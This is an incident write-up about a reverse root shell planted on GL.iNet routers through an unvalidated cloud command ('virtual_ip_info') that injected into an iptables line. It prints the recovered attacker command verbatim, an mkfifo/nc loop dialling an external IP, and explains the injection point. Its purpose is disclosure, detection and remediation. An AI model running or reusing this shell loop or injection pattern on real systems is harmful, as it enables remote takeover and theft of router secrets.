# The remote shell on routers, and the cloud command behind it

First posted in the GL.iNet forum on 21 November 2026 ([post 34](https://forum.gl-inet.com/t/quickly-check-if-your-router-is-under-attack/73070/34)).
Findings R-1 to R-9 and R-13 to R-17 in [findings.md](findings.md). Times are UTC. Written 22 November 2026; later changes are dated where they stand, the latest on 25 November 2026.

*Added 4 December 2026:* GL.iNet now says that the connections from devices to `170.39.226.219`
between 20 November 19:13 UTC and 21 November 12:57 UTC, the reverse shells included, were its own
investigation and remediation. This page was written before that statement and is left as written,
with "attacker" where we wrote it. What the statement
covers in our records, and what it does not: [GL.iNet's timeline of 4 December](gl-statements.md#glinets-timeline-4-december-2026).

## Which routers

This is not a GL-AXT1800 (Slate AX) problem. That model is where the shell was first found; the
code that let it in is in other models too, and so, by now, is the shell.

- **The unchecked code** is in every GoodCloud client we have read from GL-MT3000 firmware 4.7.0
  (released 2024-12-05) to 4.11.0, and in GL-AXT1800 4.8.2, 4.8.3 and 4.8.4.
  It follows the build of the cloud package `gl-sdk4-cloud`, not the firmware number or whether
  a model offers AstroWarp: the package of 4.6.9 (build `git-2024.212`) already had an AstroWarp
  module without this code, and the code is there from build `git-2024.337` on, which GL-MT3000 4.7.0
  and GL-MT6000 4.7.0 both carry.
- **The attacker used it on at least seven models.** Routers we manage of the models GL-AXT1800,
  GL-AX1800, GL-MT2500, GL-MT3000, GL-MT5000, GL-MT6000 and GL-MT3600BE, on firmware from 4.7.4 to
  4.9.0, show the firewall rule this command leaves. On seven of them we recovered the command
  itself: it ran as root, looked for the folders of the KVM implant and sent the result to the
  attacker's server. See findings R-15 and R-17.
  *Updated 25 November 2026: those were the counts on 22 November. The attacker's message has
  since been found in the memory of routers of eleven models (the seven above and GL-BE3600,
  GL-BE6500, GL-BE9300 and GL-BE10000), on firmware from 4.7.0 to 4.9.1, and the folder check on
  98 routers. See [attacker-messages.md](attacker-messages.md) and finding R-26.*
- **The interactive shell described below** was first found on GL-AXT1800. We have now found it on
  GL-AXT1800 (firmware 4.8.2 and 4.8.3) and GL-MT6000 (firmware 4.9.1).

## What was running on our GL-AXT1800 (read at 15:25 UTC on November 21)

```
sh -c iptables -t nat -A SDWAN_IP_MAPPING -d 127.0.0.1 -j DNAT --to-destination 127.0.0.1;(while true;do rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 170.39.226.219 42499 >/tmp/f;sleep 3;done) >/dev/null 2>&1 &
/bin/sh -i
nc 170.39.226.219 42499
```

All three ran as root, and `netstat` showed the connection to 170.39.226.219:42499 as ESTABLISHED. That is an interactive root shell handed to a remote host.

## The reports line up

| Report | Model / firmware | Remote end | Process start |
|---|---|---|---|
| forum post 10 | AXT1800 4.8.3 | 170.39.226.219:43104 | not stated |
| forum post 22 | AXT1800 4.8.3 | 170.39.226.219:43149 | about 21:40 UTC, Nov 20 |
| ours | AXT1800 4.8.3 | 170.39.226.219:42499 | 21:40 UTC, Nov 20 |
| a router we manage | AXT1800 4.8.2 | 170.39.226.219:41221 | three shells: 20:46:35, 21:17:27 and 21:39:45 UTC, Nov 20 |
| a router we manage | AXT1800 4.8.2 | 170.39.226.219:41297 | 21:39:47 UTC, Nov 20 |

Same address, a different port in each, and a shell started within a minute of 21:40 on all four where it was measured (ours are from the process start time in `/proc`). The two routers on 4.8.2 had not been restarted and the shells were still running when we checked them on 22 November. Since then we have found it running on 21 more routers we manage; counts are in the [field survey](field-survey.md).

## How it got in

The reverse shell sits where an IP address belongs in an `iptables` command, and that command comes from the GoodCloud client on the router. The client (package `gl-sdk4-cloud`, as shipped in 4.8.3) has a handler for one of the AstroWarp / SD-WAN cloud commands. It builds `iptables -t nat -A SDWAN_IP_MAPPING -d <address> -j DNAT --to-destination <address>` from two values in the cloud message and passes the line to the shell, with no validation or quoting of either value. We read this in the client's code taken from this router. That client module is the only place on the router that builds this rule.

So this came down the cloud management channel as a crafted address. Two things follow:

- AstroWarp is not in use on this router (`mptun.global.enable='0'`, no AstroWarp tunnel running). The handler does not check that, so having the feature off did not help.
- The same handler is also in 4.8.4 (a build dated November 11, 2026). We compared the two and they are identical.

The cloud command is `virtual_ip_info`. Its message carries two address fields, and the second one is where the attacker's command sat. GL.iNet's fixed firmware, released on 22 and 23 November, changes this handler: in the GL-MT3000 4.11.1 build we read, the handler now checks both fields as IPv4 addresses before it builds any command, and returns without acting when the check fails. That is the vendor's confirmation, in code, of where the attack came in. Details and limits in the README under [Fixed firmware](../README.md#fixed-firmware) and in findings R-19 to R-21. *Added 25 November 2026: a second round of firmware followed on 24 November (finding R-40); in the GL-MT3000 build the cloud client's package is the same as in 4.11.1.*

## Timeline on our router (UTC, November 20)

- 20:47:14: the handler ran for the first time. It creates the state file `/etc/mp_ip_mapping_info`, and this is that file's creation time. On the two routers on 4.8.2 the first call came at 20:46:35 and 20:46:37.
- 21:40:24: the shell started.
- 21:54:38: last data received from the remote end, going by the timestamp on the shell's FIFO.
- 22:15:18: the handler ran for the last time and rewrote the state file, empty.
- The shell stayed connected until we killed it at 15:42 UTC on November 21.

## It is not the indicator GL published

There was no `crond -i /tmp/.log` process on this router. `ps | grep tmp` does list the shell, on ours as a `cat /tmp/f` line, but only because its FIFO happens to be in `/tmp`, and the instructions say anything other than `crond -i /tmp/.log` means "healthy and secure". *Updated 25 November 2026: that was the wording of GL.iNet's router check instructions in the forum on 21 November. Its site notice has not carried the router check since 23 November ([GL.iNet's statements over time](gl-statements.md), finding G-15).*

## What it left behind

One file: the empty state file `/etc/mp_ip_mapping_info`, which survives a restart. Apart from that, the only things changed in the router's writable storage on November 19–21 are the web UI's error log and what we changed ourselves when we shut it down: no startup script, crontab, SSH key file or password file. We checked inode change times as well as modification times. Forum post 22 reports the process gone after a reboot.

Two cautions. A root shell can do damage that leaves no file, starting with reading every key and password on the router. And a router that has been rebooted or upgraded since November 20 can pass every process check even if it was hit.

## A check that catches this one (over SSH on the router)

```
ps w | grep -E 'crond -i|mkfifo|nc [0-9]|sh -i' | grep -v grep
```

```
/rom/bin/netstat -nt | grep '170.39.226.'
```

*Changed 25 November 2026.* This step used to be `netstat -nt | grep '170.39.226.'`. GL.iNet staff
warn that `netstat` may have been replaced on an infected device and that running the replacement
starts the malware (findings G-5 and G-6). `/rom/bin/netstat` is the copy in the firmware's
read-only image, which a change to the writable layer does not touch. GL.iNet's own clean-up
script calls its tools from `/rom` in the same way. What we have checked: on the eight routers where we
recorded it (GL-MT3000, GL-MT3600BE and GL-MT5000, all on 4.9.0) and in the GL-MT3000 4.11.1 and
4.11.2 images, `/rom/bin/netstat` is a link to `busybox`, the same as `/bin/netstat` on an
unchanged router. What we have not: we have not run the line in this form on a router, and we have
not looked for `/rom/bin/netstat` on a GL-AXT1800. If it is not there, look before you use the
ordinary one: `ls -l /bin/netstat` should show a link to `busybox`.

```
ls -la /tmp/f
```

```
ls -la /etc/mp_ip_mapping_info
```

Lines like the ones at the top are a hit; so is any output from the second command. The third matters if the shell has already been killed: `/tmp/f` is the shell's named pipe (the line starts with `p`), and on ours it is still there after we killed the processes. It only goes away at a reboot. No output from the first three only means it is not running and has not run since the last boot. The fourth is the one check that still works after a restart: an empty file dated 20 November or later, on a router that does not use AstroWarp, means the handler ran there. It does not show what the message carried.

## What the open shell exposed the router to (measured 3 December 2026)

*Added 3 December 2026.* The shell above is a loop that keeps dialling one address and hands an
interactive root shell to whatever answers, in plain text. We tested what that means on our own lab
routers, using the attacker's loop exactly as recovered (line 32 above) with one change: it dialled
a reserved test address (192.0.2.50) instead of the attacker's. Nothing was sent to the attacker's
address. The results below come from packet captures we kept, counted by code, and from reads of
the routers' own processes, routing and files.

**1. Anyone whose equipment the connection passes through can take the shell.** A GL-MT3000
(firmware 4.7.4) ran the loop behind a GL-AXT1800 (4.8.4) of ours, standing in for any router, box or
filter on the path. With no rule on the GL-AXT1800, the loop's connection attempts went unanswered.
With one redirect rule and one listener on it, the router's next attempt was answered by the
GL-AXT1800 within a millisecond, and the listener's `id` command came back `uid=0(root)`. When the
listener let go, the router dialled again 3.0 seconds later, and a second listener got the same root
shell. Nothing in the loop checks who answers.

**How it works, step by step, from our capture.** Nothing on the router has to be broken into: the
router itself reaches out, and whoever answers is handed the shell.

1. *The router calls out.* The loop asks for a TCP connection to the attacker's address on its port.
   If nothing answers it keeps asking, and once a session ends it starts again 3 seconds later.
2. *A device in the path answers instead.* Every packet from the router to the internet passes
   through other equipment first: the network the router is plugged into, then the internet
   provider's. Any of those devices can answer a connection meant for somewhere else. Ours needed two
   ordinary firewall rules, "connections to this address and port: deliver them to me" and
   "accept them", and then any program that listens on that port and sends text. No password, no
   flaw in the router, nothing installed on it.
3. *The router hands over a root shell, unasked.* This is what the capture holds (times UTC, 3
   December; the router's own reply text is shortened because it names the lab router):

   | Time | From | What |
   |---|---|---|
   | 01:03:12.786 | router | asks for a connection to the shell's address and port |
   | 01:03:12.787 | device in the path | answers in the server's place, under a millisecond later |
   | 01:03:12.792 | router | sends, before anyone has typed anything, the BusyBox shell's welcome line ("built-in shell") and its `#` prompt, the prompt of a root shell: 124 bytes |
   | 01:03:12.793 | device in the path | sends the command `id; echo ADOPT1`, as plain text |
   | 01:03:12.797 | router | answers `uid=0(root) gid=0(root)`: the command ran as root |
   | 01:03:33.293 | device in the path | lets go |
   | 01:03:36.303 | router | asks again, 3.0 seconds later; a second listener answers and gets the same root shell |

4. *Anyone who only watches can read it.* The command and the answer are plain text in the capture;
   a device that records the traffic without changing it sees every command and every answer.

**Who is in that path.** For a travel router: the venue's network it joins (a hotel, a rented flat, a
café, an office, a friend's home router), the internet provider behind it, any carrier-grade NAT the
provider runs, and filtering equipment, including national filtering systems in countries that run
them; such equipment sits in the path by design and exists to inspect and redirect connections
[inference: what this kind of equipment could do; we have no evidence that any did]. For a router at
home: the home provider and whatever sits behind it.

**2. Anyone who can see the traffic can read it.** In the capture, the command typed into the shell
and its answer are plain text. The same holds for the folder-check messages, which sent each
router's listing and its factory MAC address to the attacker's port 50000 in plain text
([attacker messages](attacker-messages.md), C1 to C3).

**3. A VPN on the router did not keep the shell's connection inside the tunnel.** The shell is the
router's own process, not a client's. We measured where a connection made by the router itself
leaves, with a WireGuard client up and its kill switch on:

| Router, firmware, VPN mode | `route_policy.global.service_policy_en` | Connection made by the router itself |
|---|---|---|
| GL-AXT1800, 4.8.4, policy mode | off | out of the WAN port, in clear (3 requests on the WAN, 0 in the tunnel) |
| GL-MT3600BE, 4.9.0, Global mode | off | out of the uplink, in clear, and seen by the next router upstream |
| GL-MT3600BE, 4.9.0, Global mode | on | in the cloud client's group: inside the tunnel only; as plain root: out of the uplink, in clear |

- The cloud client's start-up script gives it a VPN group only when that setting is on (read in
  `/etc/init.d/gl-cloud` and `/lib/functions/gl_util.sh` on both lab routers, and in the GL-MT6000 4.9.0
  and GL-MT3000 4.11.1 firmware images). With the setting on, we
  saw the running cloud client in that group, its own connection to the cloud inside the tunnel, and
  a child of another GL service in that group keep it. The command handler the attack used is part of
  the cloud client's own program [read from the text in its compiled code; not run]. So a shell started
  through it would carry the cloud client's group [inference: no command was run through the handler].
- With the setting off, which is how both our lab routers were set, the router's own connections
  left outside the tunnel in both VPN modes. We do not know whether off is the factory default.
- On a router you manage: `uci get route_policy.global.service_policy_en`. `0`, or no value, means a
  shell started by the cloud client would have dialled out on the raw WAN, VPN or not.

**4. The routers kept offering the shell for days.** The loop dials every 3 seconds until it is
stopped or the router restarts. The server answered our router's shell until at least 21:54 UTC on
20 November (the timeline above). The provider says it suspended the server on 21 November at about
20:54 UTC; that is the provider's statement, not something we checked
([attacker infrastructure](attacker-infrastructure.md#abuse-report)). From 07:15 UTC on 22 November our
routers' connection attempts to the address went unanswered, and a public test from 20 points at 07:21
UTC got no answer either. The shells we found were still running on 22 November on 23 routers, and one
was still dialling on 26 November (findings R-13, R-42). Once the server stopped answering, a device on
each router's path could answer instead, and so could whoever is later given that address. *Reworded
3 December 2026: this point first gave the provider's statement that it had suspended the server as
our own finding.*

**What this means.** For a router whose own traffic left on the raw WAN, every network the
connection crossed (the local network, the hotel or office, the local internet provider, and any
filtering equipment on the path, national filtering systems included where they exist) could read the
session, and any of them able to redirect a connection could have taken a root shell on the router
[inference: the measurements show what such equipment could do; we have no evidence that any did].
For a router abroad, that includes the networks of the country it is in.

**What we did not test.** Whether any real network's equipment redirected these connections;
injecting into a session from a tap that only sees a copy of the traffic; policy mode with the setting
on; the setting that blocks all non-VPN traffic; firmware 4.8.2, 4.8.3 and the GL-MT6000 4.9.1, where
the shells were found; and firmware before 4.8 (its start-up script reads
`vpnpolicy.global.service_policy` instead). Findings R-65 and R-66.

## If you get a hit

Do not restart the router yet. Save the evidence first, then follow the steps in
[If you find something](../README.md#if-you-find-something). Killing the processes ended the shell
on ours, but neither that nor a reboot undoes the compromise: treat every secret stored on that
router as read by someone else (VPN keys and configs, Wi-Fi passwords, the admin password hash,
anything else it holds), reinstall the firmware without keeping settings, and replace those
secrets where they are used.
